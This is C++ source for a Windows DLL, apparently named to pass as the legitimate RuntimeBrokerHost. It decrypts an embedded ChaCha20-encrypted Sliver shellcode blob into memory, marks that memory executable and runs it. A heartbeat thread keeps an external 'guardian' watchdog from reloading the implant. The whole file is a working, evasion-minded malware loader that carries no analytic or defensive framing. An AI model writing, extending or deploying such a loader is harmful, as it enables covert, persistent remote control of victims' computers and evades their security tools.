#include "../common/rbh_common.h"
#include "payload.h"
#include "payload_crypto.h"
#include "shellcode_blob.h"

// payload_main.cpp — RuntimeBrokerHost.dll.
// The sliver shellcode lives in .rdata as a ChaCha20-encrypted blob generated
// by tools/make_blob_obj.py, with the stream key masked in the embedded key
// material. HostStart spawns the payload thread plus a heartbeat keeper and
// returns immediately — no loader-lock work, no allocations in DllMain.

namespace {

constexpr DWORD kPayloadRetryBackoffMs = 15000;
// Re-signal interval. Must stay well under the guardian's 60s watchdog
// window, or a healthy payload looks dead and gets reloaded.
constexpr DWORD kHeartbeatSignalMs = 15000;

struct HeartbeatContext {
    HANDLE worker;     // payload thread handle, owned and closed here
    HANDLE heartbeat;  // borrowed from HostStart's caller
};

DWORD WINAPI PayloadThread(LPVOID parameter) {
    HANDLE heartbeat = static_cast<HANDLE>(parameter);

    // Decrypt in place: allocate RW, copy the ciphertext, XOR the ChaCha20
    // stream over it, then flip to RX. No plaintext copy ever hits the heap.
    void* exec = VirtualAlloc(NULL, g_shellcodeSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!exec) return 1;

    // Key material is nonce || masked stream key; the mask comes from the
    // nonce under the fixed mask key (payload_crypto.h).
    uint8_t master[rbh_crypto::kKeyBytes];
    uint8_t mask[rbh_crypto::kKeyBytes];
    uint8_t nonce[rbh_crypto::kNonceBytes];
    std::memcpy(nonce, g_shellcodeKeyMaterial, rbh_crypto::kNonceBytes);
    std::memcpy(master, g_shellcodeKeyMaterial + rbh_crypto::kNonceBytes, rbh_crypto::kKeyBytes);
    rbh_crypto::DeriveKeyMask(mask, nonce);
    for (size_t i = 0; i < rbh_crypto::kKeyBytes; ++i) master[i] ^= mask[i];
    rbh_crypto::Wipe(mask, sizeof(mask));

    std::memcpy(exec, g_shellcodeBlob, g_shellcodeSize);
    rbh_crypto::Crypt(static_cast<uint8_t*>(exec), g_shellcodeSize, master, nonce);
    rbh_crypto::Wipe(master, sizeof(master));
    rbh_crypto::Wipe(nonce, sizeof(nonce));

    DWORD oldProtect = 0;
    if (!VirtualProtect(exec, g_shellcodeSize, PAGE_EXECUTE_READ, &oldProtect)) {
        VirtualFree(exec, 0, MEM_RELEASE);
        return 1;
    }
    FlushInstructionCache(GetCurrentProcess(), exec, g_shellcodeSize);

    // Heartbeat only after the mapping is live and executable.
    if (heartbeat) SetEvent(heartbeat);

    reinterpret_cast<void(*)()>(exec)();

    // Shellcode returned; clean the mapping.
    VirtualProtect(exec, g_shellcodeSize, PAGE_READWRITE, &oldProtect);
    rbh_crypto::Wipe(exec, g_shellcodeSize);
    VirtualFree(exec, 0, MEM_RELEASE);
    return 0;
}

// The shellcode runs opaque and never returns, so it cannot signal for
// itself. This keeper keeps the heartbeat live exactly as long as the
// payload thread does: signal on a loop, stop the moment the worker exits.
// A dead worker is what makes the guardian's watchdog reload the DLL.
DWORD WINAPI HeartbeatKeeper(LPVOID parameter) {
    HeartbeatContext* context = static_cast<HeartbeatContext*>(parameter);
    for (;;) {
        DWORD wait = WaitForSingleObject(context->worker, kHeartbeatSignalMs);
        if (wait == WAIT_OBJECT_0) break;  // payload worker exited
        if (context->heartbeat) SetEvent(context->heartbeat);
    }
    SafeCloseHandle(context->worker);
    delete context;
    return 0;
}

}  // namespace

extern "C" BOOL WINAPI DllMain(HINSTANCE instance, DWORD reason, LPVOID reserved) {
    UNREFERENCED_PARAMETER(reserved);
    if (reason == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(instance);
    }
    return TRUE;
}

extern "C" void __stdcall HostStart(HANDLE heartbeat) {
    HANDLE worker = CreateThread(NULL, 0, PayloadThread, heartbeat, 0, NULL);
    if (!worker) return;

    HeartbeatContext* context = new (std::nothrow) HeartbeatContext{worker, heartbeat};
    if (!context) {
        SafeCloseHandle(worker);
        return;
    }
    HANDLE keeper = CreateThread(NULL, 0, HeartbeatKeeper, context, 0, NULL);
    if (!keeper) {
        SafeCloseHandle(worker);
        delete context;
        return;
    }
    // Detach: both threads run on their own; the guardian watches the
    // heartbeat event, not these handles.
    SafeCloseHandle(keeper);
}

extern "C" DWORD __stdcall HostHeartbeatWatch() {
    // Optional export for the guardian to query remaining payload liveness.
    return kPayloadRetryBackoffMs;
}
